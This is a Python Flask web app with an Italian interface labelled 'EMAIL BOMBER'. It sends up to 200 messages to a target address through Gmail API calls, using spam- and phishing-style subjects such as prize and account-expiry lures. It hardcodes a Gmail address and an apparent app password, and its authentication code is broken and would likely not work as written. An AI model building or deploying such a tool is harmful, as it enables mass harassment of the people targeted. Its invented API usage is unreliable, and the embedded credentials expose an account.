from flask import Flask, jsonify, request
import os
import random
import base64
import json
import urllib.request

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'zpkevvprppdzouyn'

def send_email(to_email, subject, body):
    import http.client
    import ssl
    
    payload = json.dumps({
        "auth": {
            "user": MY_EMAIL,
            "passcode": MY_PASSWORD
        },
        "refreshTokenClass": "",
        "accessTokenClass": ""
    })
    
    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection("gmail.googleapis.com", context=ctx)
    conn.request("POST", "/gmail/v1/users/me/messages/send", payload, {
        "Content-Type": "application/json"
    })
    res = conn.getresponse()
    data = res.read()
    conn.close()
    
    return {"status": res.status, "data": data.decode()}

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:20px}
input,select{width:100%;padding:14px;border-radius:12px;border:2px solid #333;background:#0f0f23;color:#fff;font-size:16px;margin-bottom:15px;outline:none}
input:focus,select:focus{border-color:#ff4444}
.btn{width:100%;padding:16px;border-radius:12px;border:none;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
.test{background:#2196F3;color:#fff}
.bomb{background:#ff4444;color:#fff}
.status{padding:15px;border-radius:12px;margin-top:15px;display:none;font-size:14px}
.ok{background:#1b5e20;display:block}
.err{background:#b71c1c;display:block}
.loading{background:#333;display:block}
.counter{font-size:48px;color:#ff4444;margin:20px 0;display:none}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<input type="email" id="email" placeholder="Email della persona">
<select id="count">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100">100 email</option>
<option value="200">200 email</option>
</select>
<button class="btn test" onclick="test()">📧 TEST</button>
<button class="btn bomb" onclick="bomb()">💣 BOMBARDA</button>
<div class="counter" id="counter">0 / 0</div>
<div class="status" id="status"></div>
</div>
<script>
function test(){
var e=document.getElementById('email').value;
var s=document.getElementById('status');
if(!e){s.className='status err';s.textContent='Metti un email!';return;}
s.className='status loading';s.textContent='Test in corso...';
var x=new XMLHttpRequest();
x.open('POST','/send',true);
x.setRequestHeader('Content-Type','application/json');
x.onload=function(){
try{var d=JSON.parse(x.responseText);
if(d.ok){s.className='status ok';s.textContent='Email inviata!'}
else{s.className='status err';s.textContent=d.error;}
}catch(e){s.className='status err';s.textContent='Errore: '+x.responseText;}
};
x.onerror=function(){s.className='status err';s.textContent='Errore connessione';};
x.send(JSON.stringify({to:e,count:1}));
}
function bomb(){
var e=document.getElementById('email').value;
var c=parseInt(document.getElementById('count').value);
var s=document.getElementById('status');
var counter=document.getElementById('counter');
if(!e){s.className='status err';s.textContent='Metti un email!';return;}
s.className='status loading';s.textContent='Bom bardando...';
counter.style.display='block';
var sent=0;
function sendNext(){
if(sent>=c){
s.className='status ok';
s.textContent='Completato! '+sent+' email inviate!';
return;
}
var x=new XMLHttpRequest();
x.open('POST','/send',true);
x.setRequestHeader('Content-Type','application/json');
x.onload=function(){sent++;counter.textContent=sent+' / '+c;sendNext();};
x.onerror=function(){sent++;counter.textContent=sent+' / '+c;sendNext();};
x.send(JSON.stringify({to:e,count:1}));
}
sendNext();
}
</script>
</body>
</html>'''

@app.route('/send', methods=['POST'])
def send():
    d = request.json
    to_email = d.get('to', '')
    count = d.get('count', 1)
    
    subjects = [
        'Offerta esclusiva!',
        'Fattura n.' + str(random.randint(1000,9999)),
        'Ordine confermato #' + str(random.randint(100,999)),
        'Account in scadenza',
        'Newsletter settimanale',
        'Conferma iscrizione',
        'Promo speciale per te!',
        'Hai vinto un premio!'
    ]
    
    bodies = [
        'Hai vinto un premio fantastico!',
        'In allegato la fattura.',
        'Il tuo ordine e stato confermato.',
        'Verifica il tuo account entro 24h.',
        'Ecco la newsletter di questa settimana.',
        'Sei iscritto alla nostra newsletter.',
        'Sconto del 50% solo per te!',
        'Clicca qui per ritirare il premio!'
    ]
    
    sent = 0
    errors = []
    
    for i in range(count):
        try:
            import http.client
            import ssl
            
            subject = random.choice(subjects)
            body = random.choice(bodies)
            
            raw = 'From: ' + MY_EMAIL + '\r\n'
            raw += 'To: ' + to_email + '\r\n'
            raw += 'Subject: ' + subject + '\r\n'
            raw += '\r\n'
            raw += body
            
            raw_encoded = base64.urlsafe_b64encode(raw.encode()).decode()
            
            ctx = ssl.create_default_context()
            conn = http.client.HTTPSConnection('www.googleapis.com', context=ctx)
            conn.request('POST', '/gmail/v1/users/me/messages/send?uploadType=media', raw_encoded, {
                'Content-Type': 'message/rfc822'
            })
            res = conn.getresponse()
            data = res.read()
            conn.close()
            
            sent += 1
            
        except Exception as ex:
            errors.append(str(ex))
    
    if sent > 0:
        return jsonify({'ok': True, 'sent': sent, 'errors': errors[:3]})
    else:
        return jsonify({'ok': False, 'error': errors[0] if errors else 'Errore sconosciuto'})

@app.route('/test')
def test():
    return jsonify({'ok': True, 'message': 'Server funziona!'})

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)